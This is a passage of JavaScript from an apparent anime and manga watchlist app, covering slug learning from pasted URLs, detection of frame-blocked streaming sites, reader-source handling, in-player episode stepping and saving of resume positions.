// Reading the show's name out of a real address. This was inline in the paste
// flow, which meant only a hand-pasted URL could teach the app anything — the
// same lesson as launchURL: one parser, so every source of a real address feeds
// the same learning.
function slugFromURL(url,tpl){
  let path=[]; try{path=new URL(url).pathname.split('/').filter(Boolean);}catch(e){return '';}
  // Where does {slug} sit in the template we're using? Split as TEXT — URL()
  // would percent-encode the braces and never match.
  const tSegs=String(tpl||'').replace(/^https?:\/\/[^/]+/i,'').split('?')[0].split('/').filter(Boolean);
  let idx=-1;
  for(let i=0;i<tSegs.length;i++)if(/\{(slug|slug_)\}/i.test(decodeURIComponent(tSegs[i]))){idx=i;break;}
  let out='';
  // {slug} may stand for SEVERAL segments — a site that addresses a show by an
  // id AND a name needs both, and returning only the first stores half an
  // address that cannot load.
  if(idx>=0&&path[idx]){
    const tail=tSegs.length-idx-1;
    const end=Math.max(idx+1,path.length-tail);
    out=path.slice(idx,end).join('/');
  }
  else{
    // Shape doesn't line up — take the segment that isn't structural or an episode.
    const STRUCT=/^(watch|anime|series|video|tv|show|title|play|stream|v|w|en|sub|dub)$/i;
    for(const seg of path){ if(STRUCT.test(seg)||/^(ep|episode|e)[-_]?\d+$/i.test(seg)||/^\d+$/.test(seg))continue; out=seg; }
  }
  return out?out.replace(/[_-]?(ep|episode)[-_]?\d+$/i,''):'';
}
// A site spells a show its own way, and the guess was one fixed recipe: hyphens,
// whichever title we happen to hold. A site that uses underscores, or romaji
// where we hold the English name, earned a 404 on the first try every time —
// while the answer sat in the slugs already learned for that same site. So read
// the house style off those and guess in it.
function siteSlugStyle(host){
  const m=slugMap()[String(host||'').toLowerCase()]||{};
  const ids=Object.keys(m);
  if(!ids.length)return null;
  const flat=s=>String(s||'').toLowerCase().replace(/[^a-z0-9]/g,'');
  let usc=0,tot=0; const score={title:0,titleEn:0,titleRo:0};
  ids.forEach(id=>{
    const slug=m[id]; if(!slug)return; tot++;
    if(slug.indexOf('_')>=0&&slug.indexOf('-')<0)usc++;
    const a=anime.find(x=>String(x.aniId)===id); if(!a)return;
    const f=flat(slug); if(!f)return;
    if(flat(a.title)===f)score.title++;
    if(flat(a.titleEn)===f)score.titleEn++;
    if(flat(a.titleRo)===f)score.titleRo++;
  });
  if(!tot)return null;
  const best=Object.keys(score).reduce((x,y)=>score[y]>score[x]?y:x,'title');
  return {sep:usc>tot/2?'_':'-', which:score[best]>0?best:''};
}
function pvSetFromURL(){
  const a=anime.find(x=>x.id===pvReturnId); if(!a)return;
  const raw=((document.getElementById('pvSetIn')||{}).value||'').trim();
  if(!raw){toast('Paste the address of the page you’re on');return;}
  const url=normSrc(raw);
  try{new URL(url);}catch{toast('That doesn’t look like a web address');return;}
  const tplNow=effectiveSource(a)||'';
  const learnedSlug=slugFromURL(url,tplNow);
  if(!learnedSlug){toast('Couldn’t read a show name from that address');return;}
  a.srcSlug=learnedSlug;
  setLearnedSlug(a,a.srcSlug,tplNow);        // keyed by site, so it can be synced and shared
  // If the address spells the show differently from the title we hold, the
  // address is the one that's demonstrably right — it's the page that loaded.
  // "Hero With No Class" vs hero-without-a-class isn't a spelling nicety: every
  // link we build from the wrong title 404s. Adopt it, and say so.
  const asWords=a.srcSlug.replace(/[-_]+/g,' ').trim();
  const flat=x=>String(x||'').toLowerCase().replace(/[^a-z0-9]/g,'');
  if(asWords.length>2&&flat(asWords)!==flat(a.title)&&!flat(a.title).startsWith(flat(asWords))){
    const nice=asWords.replace(/\b\w/g,c=>c.toUpperCase())
      .replace(/\b(A|An|The|Of|With|Without|And|Or|No|In|On|To)\b/g,w=>w.toLowerCase())
      .replace(/^./,c=>c.toUpperCase());
    a.titleAlt=a.title;                      // keep what it was, so it can be put back
    a.title=nice;
    toast(`Renamed to “${nice}”, what the site calls it`);
  }
  // If the page's shape differs from the current template, adopt the new shape
  // too — that's the same recognizer the one-paste setup uses.
  const reshaped=templatizeSearchURL(url);
  if(SRC_TOKEN_RE.test(reshaped)&&reshaped!==tplNow){
    setSource(reshaped);
    try{addSrcExample(url,a.title);refreshSrcExNote();}catch(e){}
  }
  try{save();}catch(e){}
  document.getElementById('pvSet').classList.remove('on');
  toast(`Got it. “${a.title}” is “${a.srcSlug}” here`);
  // Reload at the episode they were on, now using the learned name.
  const ep=pvWatchEp||1;
  const fixed=streamURL(a,ep).url;
  if(fixed)document.getElementById('pvFrame').src=fixed;
}
// The site's own search for this exact title, in-frame.
function pvSearchHere(){
  const a=anime.find(x=>x.id===pvReturnId); if(!a)return;
  const u=findUrl(a);
  if(!u||u==='about:blank'){toast('No source to search');return;}
  document.getElementById('pvFrame').src=u;
  pvCanNav=false; renderPvNav(null);
  // Open the set panel with it: you're about to read the right name off the
  // results, and the next thing you want is somewhere to put it.
  try{pvSetPrompt();const n=document.getElementById('pvSetName');if(n)n.value='';}catch(e){}
  toast('Search the site, then set the name it uses');
}
// Offer the recovery a moment after a deep link opens — long enough not to nag
// when the page is simply loading, soon enough to be there when it 404s.
// Two different rescues used to be able to sit on the video at once — "Wrong
// page?" at 3.5s and "Still blank?" at 5s — on top of the site's own header. One
// at a time, and the more serious one wins.
let _pvWrongT=0;
function pvOfferFix(){
  const b=document.getElementById('pvWrong'); if(!b)return;
  b.classList.remove('on'); clearTimeout(_pvWrongT);
  _pvWrongT=setTimeout(()=>{
    const blocked=document.getElementById('pvBlocked');
    if(blocked&&blocked.classList.contains('on'))return;   // nothing painted — that panel is the useful one
    // If this site has already been given room to open tabs, the last line is
    // how you take that back — which is what somebody complaining about tabs
    // actually needs, and it was buried in Sources.
    try{
      const last=b.querySelector('.pv-wrong-last'), loose=pvLooseLine();
      if(last)last.textContent=loose||'Screen stayed blank? This site may refuse to play in here';
    }catch(e){}
    b.classList.add('on');
  },3500);
}
let _pvBlockT=0;
// There is NO reliable client-side test for "did this site refuse to be framed".
//
// The obvious one — read the frame's location, expecting about:blank on a
// refusal and a SecurityError on a real page — was tried and measured wrong:
// github.com, which sends X-Frame-Options: DENY, throws SecurityError exactly
// like a page that loaded. Same for contentWindow.length (0 in both cases).
// Cross-origin isolation is doing its job; the browser deliberately refuses to
// tell a page whether its frame was blocked.
//
// So the verdict comes from where the headers ARE readable: the Action fetches
// each source host and publishes whether it sets X-Frame-Options or a
// frame-ancestors policy, the same way it publishes reader codes. See
// hostFrames() below.
// Reachable? A no-cors request tells us nothing about the RESPONSE, which is
// fine — we only need to know whether anything answered at all. It resolves
// (opaque) for a live host that merely refuses framing, and rejects when the
// name doesn't resolve or nothing is listening.
async function pvProbeHost(host,t,d,btn){
  let alive=false;
  try{
    const c=new AbortController(); const to=setTimeout(()=>c.abort(),6000);
    await fetch('https://'+host+'/',{mode:'no-cors',signal:c.signal,cache:'no-store'});
    clearTimeout(to); alive=true;
  }catch(e){alive=false;}
  if(alive){noteFrame(host,false,true);return;}   // reachable but won't frame — settled
  // Framing was never the problem, so drop the verdict the load handler just
  // recorded. Left in place it would reach "refuses" after two tries and send
  // Watch out to the browser silently — landing on the same dead host with no
  // explanation, which is strictly worse than this panel.
  try{const m=frameLog(); delete m[host]; saveFrameLog(m);}catch(e){}
  if(t)t.textContent='This source isn\u2019t reachable';
  if(d)d.textContent=host+' didn\u2019t answer. If it moved or shut down, pick a different source.';
  // Opening a dead host in the browser fails the same way, so don't offer it.
  if(btn){btn.textContent='Change source';btn.setAttribute('onclick','closePlayer();openSheet(\'sourceSheet\')');}
  /* no browser hand-off: a host that answers nothing fails there too */
}
// Reload what's already loaded. A verification gate often passes on a second
// attempt, and this keeps that inside the app rather than punting you out.
function pvRetryFrame(){
  const f=document.getElementById('pvFrame'); if(!f)return;
  const box=document.getElementById('pvBlocked'); if(box)box.classList.remove('on');
  const u=f.src; f.src='about:blank';
  setTimeout(()=>{f.src=u;try{pvWatchBlocked(f);}catch(e){}},60);
  toast('Trying again\u2026');
}
function pvWatchBlocked(f){
  const box=document.getElementById('pvBlocked'); if(!box)return;
  const host=srcHost(f.src||'');
  box.classList.remove('on'); clearTimeout(_pvBlockT);
  if(f._pvSrcSeen!==f.src){f._pvSrcSeen=f.src;f._pvAuto=0;}   // new episode = new chance
  const btn=box.querySelector('.parse-btn');
  const show=()=>{
    box.classList.add('on');
    const t=box.querySelector('.pv-blocked-t'),d=box.querySelector('.pv-blocked-s');
    const v=host?framesVerdict(host):'unknown';
    // A blank frame has three different causes and they are not the user's fault
    // in any of them. Saying which one it is stops the app looking broken when
    // it is working exactly as it should.
    if(v==='unknown'){
      // The host had a "prove you're human" gate up when we measured it. Those
      // gates refuse to render inside another app, and the pass earned in a
      // browser isn't visible in here — a phone deliberately walls the two
      // apart. Only the site itself can lift that, so this explains rather than
      // pretends there's a fix.
      if(t)t.textContent='This site wants to verify you';
      if(d)d.textContent='It\u2019s asking to check you\u2019re human, and it won\u2019t do that inside an app. Nothing\u2019s broken on your end.';
    }else if(v==='sandbox'){
      if(t)t.textContent='This site won\u2019t play in the app\u2019s player';
      if(d)d.textContent='It refuses to run in a sandboxed frame, and the sandbox is what stops a player page opening things over the app. It plays fine in a browser.';
    }else if(v==='blocked'){
      if(t)t.textContent='This site won\u2019t open in the app';
      if(d)d.textContent='It doesn\u2019t allow being shown inside other apps.';
    }else{
      if(t)t.textContent='Still blank?';
      if(d)d.textContent='It may just be slow. Give it another go.';
    }
    if(btn){
      // A confirmed refusal has nowhere to go inside the app — offering only
      // "Change source" makes the show unwatchable on a source that works
      // perfectly well in a browser. Somewhere beats nowhere.
      // Retrying a sandbox refusal changes nothing, so it is not offered.
      const again=v!=='blocked'&&v!=='sandbox';
      btn.textContent=again?'Try again':'Open in browser';
      btn.setAttribute('onclick',again?'pvRetryFrame()':'pvOpenExternal()');
    }
    const w=document.getElementById('pvWrong'); if(w)w.classList.remove('on');
    // "Won't embed" and "this host is gone" look identical from in here — both
    // paint an error page — but they need opposite advice. A no-cors probe
    // separates them, because it only resolves if something answered.
    if(host)pvProbeHost(host,t,d,btn);
  };
  // A slow site can paint after the deadline. Whenever the frame really loads,
  // the panel goes away again — it used to stay up over a page you could see.
  const painted=()=>{
    // A load event proves nothing about whether the SITE rendered — a refused
    // frame fires one too, because the browser's own "refused to connect" page
    // is a load. Clearing the timer on it is what left that error sitting there
    // with no way out: the panel that offers the browser never got to appear.
    //
    // So a load only stands the panel down for a host known to frame. Anywhere
    // else the deadline keeps running, and if the site really did paint, the
    // panel is one tap to dismiss — far better than a dead end with no exit.
    const v=host?framesVerdict(host):'unknown';
    if(v==='ok'){clearTimeout(_pvBlockT);box.classList.remove('on');}
  };
  // One listener, not one per episode. These used to stack up across a binge;
  // now that the handler writes to the ledger, stale copies would count a single
  // refusal several times over and blacklist a site that works.
  try{if(f._pvPainted)f.removeEventListener('load',f._pvPainted);}catch(e){}
  f._pvPainted=painted;
  try{f.addEventListener('load',painted);}catch(e){}
  // Retry once on our own before bothering the user. A verification gate very
  // often clears on the second load — the first request is what triggers it —
  // so a panel that appears without the app having tried again is a panel that
  // half the time didn't need to exist. Once only, and never for a host already
  // known to refuse, where reloading is just a slower way to fail.
  const canAuto=!f._pvAuto&&framesVerdict(host)!=='blocked';
  _pvBlockT=setTimeout(()=>{
    if(canAuto){
      f._pvAuto=1;
      const u=f.src; f.src='about:blank';
      setTimeout(()=>{f.src=u;},60);
      _pvBlockT=setTimeout(show,9000);
      return;
    }
    show();
  },6000);
}
// THERE IS NO BUILT-IN READING SOURCE.
//
// There used to be one, hardcoded, with a rotating per-site token this file had
// to keep guessing at — a constant that went stale the moment the site changed
// it, which a hardcoded value guarantees eventually. The official app had
// already stopped shipping it: sending somebody to a site they never picked is
// the app making a choice on their behalf, and that is not a choice worth
// defending to anyone who asks.
//
// Now neither build ships one. Read opens the reader YOU set; with none set it
// asks which, once, and remembers. Everything underneath — learned slugs, the
// chapters feed, per-site URL shapes — is keyed by host and never cared which
// host it was, so dropping the default removed a default and nothing else.
let _readerCodes=null,_feedSeries=null,_frameVerdicts=null;
// The Action commits chapter refreshes with [skip ci], which skips every
// workflow for that commit — the Pages build included. So the copy served
// alongside the app can sit a day or more behind what the Action actually
// found; it did, and the notify worker missed two chapter releases because of
// it. raw.githubusercontent serves what is on main with no build in between.
//
// The same-origin copy stays as the fallback, and it matters: it's the one the
// service worker caches, so it is what answers offline, on a flaky connection,
// or if GitHub rate-limits.
const CHAPTERS_LIVE='https://raw.githubusercontent.com/theteknojunkie456/anime-list/main/data/chapters.json';
async function readerCodes(){
  if(_readerCodes)return _readerCodes;
  const apply=d=>{
    _readerCodes=(d&&d.readers)||{};
    _feedSeries=(d&&d.series)||{};
    _frameVerdicts=(d&&d.frames)||{};
  };
  // Whichever answers with real data wins, freshest first.
  for(const url of [CHAPTERS_LIVE+'?cb='+Math.floor(Date.now()/300000),
                    'data/chapters.json?cb='+Math.floor(Date.now()/3600000)]){
    try{
      const r=await fetch(url);
      if(!r.ok)continue;
      const d=await r.json();
      if(d&&d.series){apply(d);return _readerCodes;}
    }catch(e){}
  }
  apply(null);
  return _readerCodes;
}
// The name THIS reader uses for this series, worked out by the Action from every
// alias AniList and MangaUpdates publish. It beats anything derived from the
// title: "The Patron of Villains" is raising-villains-the-right-way on one reader,
// and no amount of slugifying gets you there.
function feedRec(a){
  try{
    if(!_feedSeries)return null;
    const flat=t=>String(t||'').toLowerCase().replace(/[^a-z0-9]/g,'');
    const byId=a&&a.aniId&&_feedSeries[String(a.aniId)];
    return byId||Object.values(_feedSeries).find(v=>{
      const want=flat(a&&a.title);
      return want.length>3&&[...(v.names||[]),v.title].filter(Boolean).some(n=>{
        const f=flat(n);return f===want||(f.length>5&&want.length>5&&(f.includes(want)||want.includes(f)));
      });
    })||null;
  }catch(e){return null;}
}
function feedSlug(a,host){
  if(!host)return '';
  const rec=feedRec(a);
  return (rec&&rec.readSlug&&rec.readSlug[host])||'';
}
// Warm it early so the first Read of a session already has today's code.
setTimeout(()=>{try{readerCodes();}catch(e){}},1800);
function readSource(){try{return localStorage.getItem('read_src')||'';}catch{return'';}}
function usingDefaultReadSource(){return !readSource();}
// A per-title pin (a.srcUrl) overrides the global reading source for that title.
function effectiveReadSource(a){return (a&&a.srcUrl&&String(a.srcUrl).trim())||readSource();}
// Can this source point at a specific chapter, or only at the series? A reader's
// series page — /comics/<name> — is what the paste flow gets from a series
// address, and there is nowhere in it to put a number.
function readHasChapter(a){
  const src=effectiveReadSource(a);
  return !!src && /\{(ch|ch2|ch3|chapter|ep|ep2|ep3|episode)\}/i.test(src);
}
function readURL(a,chArg){
  const src=effectiveReadSource(a);
  const ch=(chArg>0?chArg:(a.ep||0)+1);
  // Nothing set means no link, on both builds. readManga answers an empty string
  // by asking which reader to use, which is the honest reply to a question the
  // app has not been told the answer to.
  if(!src)return '';
  if(SRC_TOKEN_RE.test(src)) return fillSourceTokens(src,a,ch);   // {slug}/{query}/{titleRomaji}…; {ch}=the chapter
  return src;
}
async function readManga(id,chArg){
  const a=anime.find(x=>x.id===id); if(!a) return;
  if(kindOf(a)!=='read'){toast('Read is for your reading list');return;}
  const _web=(typeof V1_PUBLIC!=='undefined'&&V1_PUBLIC);
  pvReturnId=id;
  const ch=(chArg>0?chArg:0);
  // The feed carries what the READER calls this series — one serves
  // /comics/star-embracing-swordmaster, not /comics/the-stellar-swordmaster —
  // and without it the URL falls back to a slug made from the title, which
  // 404s. That fallback fired whenever a chapter was tapped before the feed
  // finished loading, so wait for it. It's cached after the first fetch, so
  // this costs nothing on every subsequent tap.
  try{await readerCodes();}catch(e){}
  const url=readURL(a,ch);
  // Same rule watching already follows: the official app hands the destination to
  // the browser rather than presenting someone else's pages inside its own
  // chrome. This path was missed when watchAnime was fixed — reading framed the
  // site exactly as watching used to.
  // The web version does the same: it opens the page, it does not frame it. With
  // no link yet there is no Sources sheet for reading there, so it opens the one
  // place a link goes, on this title's own page.
  if(_web&&!url){
    toast('Paste this series\u2019 link first');
    try{ if(detailId!==id)openDetail(id); const el=document.getElementById('dtPin'); if(el){el.style.display='block'; const i=document.getElementById('dtPinIn'); if(i){i.scrollIntoView({block:'center'}); i.focus();}} }catch(e){}
    return;
  }
  if((typeof IS_NATIVE!=='undefined'&&IS_NATIVE)||_web){
    if(!url){showNoSourcePrompt();return;}
    pvWatchEp=ch||((a.ep||0)+1);
    pvOpenTime=Date.now();
    try{armExternalWatch(a,pvWatchEp);}catch(e){}
    openExternal(url);
    return;
  }
  if(!url){showNoSourcePrompt();return;}
  pvOpenTime=Date.now();                       // reading never had a clock — nothing was ever banked
  _pvReadFrom={ep:a.ep||0,status:a.status};    // where this sitting started, so one Undo covers all of it
  document.getElementById('pvTitle').innerHTML=escH(a.title)+(ch?` <span class="pv-ep">Ch ${ch}</span>`:'');
  const ext=document.getElementById('pvExt');
  // Same 404 recovery as watch: load the reading site IN-FRAME so its own search is
  // one tap away, rather than kicking out to a new tab and typing the title again.
  const findRead=(usingDefaultReadSource()||!/\{title\}|\{slug\}/.test(readSource()))?readSource():readSource().replace(/\{title\}/g,encodeURIComponent(a.title)).replace(/\{slug\}/g,streamSlug(a.title));
  ext.onclick=()=>{document.getElementById('pvFrame').src=findRead;};
  document.getElementById('pvFrame').src=url;
  document.getElementById('playerView').classList.add('on');
  try{document.documentElement.classList.add('watching');}catch(e){}
  pvWatchEp=ch||null;           // which chapter this is, so leaving can bank it
  savePvSession(id,ch,'read');  // survive an iOS background/reload mid-read
  pvCanNav=false; renderPvNav(null);   // no episode stepping while reading
  // Reading never had this. A reader names each series its own way — and some
  // append a per-series code no title can predict — so landing on the wrong page
  // is normal and there was no way to correct it. Same bar the watch side gets.
  _pvSpell=0; pvOfferFix();
}
// ─── IN-PLAYER BINGE CONTROLS ────────────────────────────────────────────────
// Step episodes or bank-and-advance without leaving the player. Only wired up
// when a custom source can address a specific episode (an {ep} token) — otherwise
// the nav bar stays hidden.
// Next/Prev episode used to build its own URL from the title, which meant it
// ignored everything that makes a link correct: a per-title pinned link, the
// slug learned from "Set the right one", and every token except {slug}/{ep}.
// So a show whose site spells it differently 404'd on Next even after being
// corrected — the fix didn't survive the one button most likely to need it.
// One builder for every episode link now.
function episodeURL(a,ep){
  const src=effectiveSource(a);
  if(!src||!/\{ep\d?\}/i.test(src))return null;   // no way to address an episode
  return fillSourceTokens(src,a,ep);
}
// ── "I'm on this one" ──────────────────────────────────────────────────────
// The follow-along above only fires when the frame NAVIGATES. Sites whose player
// swaps episodes in place never do, so the header can read
// Ep 2 while Episode 4 is playing, and every later auto-mark is measured from the
// wrong number. Nothing in the frame can tell us — but the person is looking
// straight at the real number, and one tap is cheaper than any heuristic.
//
// Setting it to N banks 1..N-1 as watched (you don't reach episode 4 without the
// three before it) and leaves N as the one in progress. The frame is not touched:
// they are already watching it.
let _pvEpSetVal=0;
function pvEpSetOpen(){
  if(!pvReturnId)return;
  const a=anime.find(x=>x.id===pvReturnId); if(!a)return;
  _pvEpSetVal=pvWatchEp||1;
  const box=document.getElementById('pvEpSet'), t=document.getElementById('pvTitle');
  if(!box)return;
  box.hidden=false; if(t)t.style.display='';    // its own row now — the title stays
  pvEpSetPaint();
  try{hydrateIcons(document.getElementById('pvEpSet'));}catch(e){}
}
function pvEpSetClose(){
  const box=document.getElementById('pvEpSet'), t=document.getElementById('pvTitle');
  if(box)box.hidden=true; if(t)t.style.display='';
}
function pvEpSetPaint(){
  const n=document.getElementById('pvEpSetN'); if(n)n.textContent=_pvEpSetVal;
  // The button used to say "I'm here", which is true but doesn't say what it
  // will do. Naming the episode it's about to set means the number and the
  // confirmation agree before you press anything.
  const a=pvReturnId?anime.find(x=>x.id===pvReturnId):null;
  const t=document.getElementById('pvEpSetGoT');
  if(t)t.textContent='I\u2019m on '+(a&&kindOf(a)==='read'?'Ch ':'Ep ')+_pvEpSetVal;
  const q=document.querySelector('.pv-epbar-q');
  if(q)q.textContent=(a&&kindOf(a)==='read')?'Which chapter are you on?':'Which episode is playing?';
}
function pvEpSetStep(d){
  const a=pvReturnId?anime.find(x=>x.id===pvReturnId):null;
  const max=a?epCeiling(a):9999;      // what has aired, not what is promised
  _pvEpSetVal=Math.max(1,Math.min(max,_pvEpSetVal+d));
  pvEpSetPaint();
}
function pvEpSetApply(){
  const a=pvReturnId?anime.find(x=>x.id===pvReturnId):null;
  if(!a){pvEpSetClose();return;}
  const ep=Math.max(1,_pvEpSetVal), read=kindOf(a)==='read';
  const before=a.ep||0, beforeWatch=pvWatchEp||1;
  if(ep>1)applyWatched(pvReturnId,ep-1);
  pvWatchEp=ep;
  pvSetResume(0);                      // a resume point from another episode is a lie
  pvOpenTime=Date.now();               // this episode earns its own clock
  savePvSession(pvReturnId,ep,read?'read':'watch');
  const t=document.getElementById('pvTitle');
  if(t)t.innerHTML=escH(a.title)+' <span class="pv-ep">'+(read?'Ch ':'Ep ')+ep+'</span>';
  renderPvNav(a);
  pvEpSetClose();
  try{if(!nativeFullscreen())toast('Caught up \u2014 '+(read?'Ch ':'Ep ')+ep+' in progress',5000,()=>{
    applyWatched(pvReturnId,before); pvWatchEp=beforeWatch;
    savePvSession(pvReturnId,beforeWatch,read?'read':'watch');
    if(t)t.innerHTML=escH(a.title)+' <span class="pv-ep">'+(read?'Ch ':'Ep ')+beforeWatch+'</span>';
    renderPvNav(a);
  });}catch(e){}
}
// The chip is rendered from three places; one delegated listener covers them all.
try{
  document.addEventListener('click',e=>{
    const c=e.target&&e.target.closest&&e.target.closest('.pv-ep');
    if(c){e.preventDefault();e.stopPropagation();pvEpSetOpen();}
  },true);
}catch(e){}
function renderPvNav(a){
  const nav=document.getElementById('pvNav'); if(!nav) return;
  const total=(a&&a.epTotal)||0;
  const show=pvCanNav&&total>0&&pvWatchEp>0;
  nav.style.display=show?'':'none';
  if(!show) return;
  document.getElementById('pvPrev').disabled=pvWatchEp<=1;
  document.getElementById('pvNext').disabled=pvWatchEp>=total;
  const read=kindOf(a)==='read', unit=read?'Ch':'Ep', last=pvWatchEp>=total;
  const t=document.getElementById('pvMarkT'), sub=document.getElementById('pvMarkS');
  if(t)t.textContent=last?(read?'Mark it read':'Mark it finished')
                         :(read?'Mark read & next':'Mark watched & next');
  // What pressing it actually does, spelled out: the one you're on, the one
  // you'd land on, and how much of the series that is.
  if(sub)sub.textContent=last?unit+' '+pvWatchEp+' of '+total+' \u00b7 the last one'
                             :unit+' '+pvWatchEp+' \u2192 '+(pvWatchEp+1)+' of '+total;
  const bar=document.getElementById('pvNavBar');
  if(bar)bar.style.width=Math.max(1.5,Math.min(100,(pvWatchEp/total)*100))+'%';
}
function pvGoTo(a,ep){
  const url=episodeURL(a,ep); if(!url) return;
  pvWatchEp=ep;
  pvSetResume((a.pos&&a.posEp===ep)?a.pos:0);   // this episode's point, or none
  _rp={at:0,t:0,d:0,paused:true,ep:ep};
  document.getElementById('pvFrame').src=url;
  pvOfferFix();
  document.getElementById('pvTitle').innerHTML=escH(a.title)+' <span class="pv-ep">Ep '+ep+'</span>';
  pvOpenTime=Date.now();                 // fresh clock — each episode earns its own auto-mark
  savePvSession(pvReturnId,ep,'watch');
  renderPvNav(a);
}
function pvStep(d){
  const a=anime.find(x=>x.id===pvReturnId); if(!a) return;
  const total=a.epTotal||0; if(!total) return;
  const ep=Math.min(Math.max((pvWatchEp||1)+d,1),total);
  if(ep!==pvWatchEp) pvGoTo(a,ep);
}
function pvMarkNext(){
  const a=anime.find(x=>x.id===pvReturnId); if(!a) return;
  const ep=pvWatchEp; if(!ep) return;
  applyWatched(pvReturnId,ep);            // bank this episode as watched
  const total=a.epTotal||0;
  if(total&&ep>=total){ toast('Finished '+a.title); closePlayer(); return; }
  pvGoTo(a,ep+1);
  toast('Ep '+ep+' watched · now on Ep '+(ep+1));
}
// ─── REAL PLAYBACK POSITION (native shell only) ─────────────────────────────
// Everything below this in the file infers progress: a navigation after enough
// dwell, a clock at close. Good inference, but the browser never lets the page
// see a frame of the video, so it stays inference.
//
// The native shell is not the browser. It owns the web view, so it can inject a
// script into EVERY frame — cross-origin ones included — and that script sits
// inside the streaming site, next to the <video> element, reading currentTime.
// It reports back here. When that's arriving, progress stops being a guess and
// the heuristics stand down rather than double-counting.
//
// The web build never receives these calls and loses nothing.
let _rp={at:0,t:0,d:0,paused:true,ep:0}, _posDirty=false;
// A resume point belongs to ONE episode. The shell bakes it into the script it
// injects, and that script is handed to every frame that loads afterwards — so
// finishing an episode and using the site's own "next" link would hand episode 6
// episode 5's resume point and skip twelve minutes of it. Anything that changes
// which episode we're on has to retract it.
function pvSetResume(t){
  try{
    if(typeof IS_NATIVE!=='undefined'&&IS_NATIVE)
      window.webkit.messageHandlers.wl.postMessage({type:'resume',t:Math.max(0,Math.round(t||0))});
  }catch(e){}
}
// An episode has to have been watched for a real length of time, not just a high
// fraction of whatever the player claims. A 100-second trailer reporting itself
// as 100 seconds long is 85% watched after 85 seconds, and would otherwise bank
// an episode nobody saw.
const RP_MIN_WATCH=300;
// Which sites can actually be resumed. Setting currentTime is a request: plenty
// of players wrap the element or snap back, and the app has no way to know from
// the outside. The shell tells us whether the seek landed, and we remember it per
// host — so the button stops offering "Resume at 12:04" on a site that will
// always start from zero. Two failures with nothing on the other side is the
// same evidence rule the framing ledger uses.
const SEEK_KEY='wl_seekok';
function seekLedger(){try{return JSON.parse(localStorage.getItem(SEEK_KEY)||'{}')||{};}catch(e){return{};}}
function noteSeek(host,ok){
  if(!host)return;
  const l=seekLedger(), r=l[host]||{ok:0,no:0};
  if(ok)r.ok++; else r.no++;
  l[host]=r;
  try{localStorage.setItem(SEEK_KEY,JSON.stringify(l));}catch(e){}
}
function seekWorks(host){
  if(!host)return true;                       // unknown is not a refusal
  const r=seekLedger()[host]; if(!r)return true;
  return !(r.no>=2&&!r.ok);
}
function currentWatchHost(){
  try{const a=anime.find(x=>x.id===pvReturnId);return a?srcHost(effectiveSource(a)||''):'';}catch(e){return '';}
}
window.wlNativeSeek=function(ok){
  try{
    const host=currentWatchHost();
    noteSeek(host,!!ok);
    if(!ok){
      try{logProblem('player','this site ignored a resume request',host||'unknown');}catch(e){}
      try{if(!nativeFullscreen())toast('This site starts from the beginning \u2014 scrub to '+fmtPos(_rp.t||0));}catch(e){}
    }
  }catch(e){}
};
// A watch session ends in far more ways than "tapped Back": the screen locks,
// the app is swiped away, a call comes in, iOS purges a backgrounded app without
// warning. None of those run any code of ours. Anything that only persists on a
// timer or on close will lose the last stretch, and on iOS it will lose it often.
//
// So the second is written on a separate, tiny key of its own — a few dozen
// bytes, cheap enough to rewrite on every report — while the item field (which
// is what syncs) keeps its slower cadence. The expensive write stays throttled;
// the cheap one is effectively continuous, so the worst case is the ~5 seconds
// since the last report rather than the 30 since the last save.
const POS_KEY='wl_pos';
function _posWrite(id,ep,t,d){
  try{localStorage.setItem(POS_KEY,JSON.stringify({id,ep,t:Math.round(t),d:Math.round(d),at:Date.now()}));}catch(e){}
}
function _posClear(){try{localStorage.removeItem(POS_KEY);}catch(e){}}
// On boot, fold anything the last session didn't get to write back into the item.
function restorePos(){
  let p=null; try{p=JSON.parse(localStorage.getItem(POS_KEY)||'null');}catch(e){}
  if(!p||!p.id||!p.ep||!p.t)return;
  if(Date.now()-(p.at||0)>30*86400000){_posClear();return;}   // a month old is not a resume point
  const a=anime.find(x=>x.id===p.id);
  if(!a||kindOf(a)!=='watch'){_posClear();return;}
  if(p.ep<=(a.ep||0)){_posClear();return;}                     // watched since — nothing to resume
  if((a.posAt||0)>=(p.at||0))return;                           // the item already has this or newer
  a.pos=p.t;a.posOf=p.d;a.posEp=p.ep;a.posAt=p.at;
  try{save();}catch(e){}
}
function flushPos(){ if(!_posDirty)return; _posDirty=false; try{save();}catch(e){} }
try{window.flushPos=flushPos;}catch(e){}   // the shell calls this by name on suspend
try{setInterval(()=>{try{flushPos();}catch(e){}},30000);}catch(e){}
// Every way out of a session that fires anything at all. pagehide and freeze are
// the ones that survive a swipe-away on iOS; visibilitychange covers the lock
// screen and the app switcher.
try{
  document.addEventListener('visibilitychange',()=>{if(document.hidden)try{flushPos();}catch(e){}});
  window.addEventListener('pagehide',()=>{try{flushPos();}catch(e){}});
  window.addEventListener('freeze',()=>{try{flushPos();}catch(e){}});
  window.addEventListener('beforeunload',()=>{try{flushPos();}catch(e){}});
}catch(e){}
function fmtPos(sec){
  sec=Math.max(0,Math.round(sec||0));
  const m=Math.floor(sec/60),ss=sec%60;
  return m>=60?`${Math.floor(m/60)}h ${m%60}m`:`${m}:${String(ss).padStart(2,'0')}`;
}
// A stored position only means anything for the episode it was taken on, which
// is the next unwatched one. Once you've moved past it, it's history.
function resumeAt(a){
  if(!a||kindOf(a)!=='watch'||!a.pos||!a.posEp)return 0;
  if(a.posEp!==((a.ep||0)+1))return 0;
  return a.pos;
}
// The number is worth showing even where we can't jump to it — you can scrub to
// it yourself — but the BUTTON shouldn't say "Resume" if pressing it won't.
function canResumeHere(a){
  try{return seekWorks(srcHost(effectiveSource(a)||''));}catch(e){return true;}
}
const RP_FRESH_MS=45000;                 // no report in this long → assume it stopped
const RP_DONE=0.85;                      // 85% of runtime = watched; clears credits
function realPlaybackLive(){return !!_rp.at&&(Date.now()-_rp.at)<RP_FRESH_MS;}
// The one address we can be certain about: the page that is playing the episode
// you are watching right now. Everything else the app knows about a site's naming
// had to be typed in. This is free, and it is the site's own spelling — so the
// next episode, and every show after it, builds a link that works.
//
// Only from the source's own host. The probe runs in every frame by design, ads
// included, and an ad frame reporting its own address must not rename anything.
// The address comes from the shell's frameInfo rather than the page, so a frame
// can lie about a lot but not about where it is.
function noteLiveURL(u){
  try{
    if(!u)return;
    const a=anime.find(x=>x.id===pvReturnId); if(!a||kindOf(a)==='read')return;
    const tpl=effectiveSource(a); const want=srcHost(tpl); if(!want)return;
    const got=new URL(u).hostname.replace(/^www\./,'').toLowerCase();
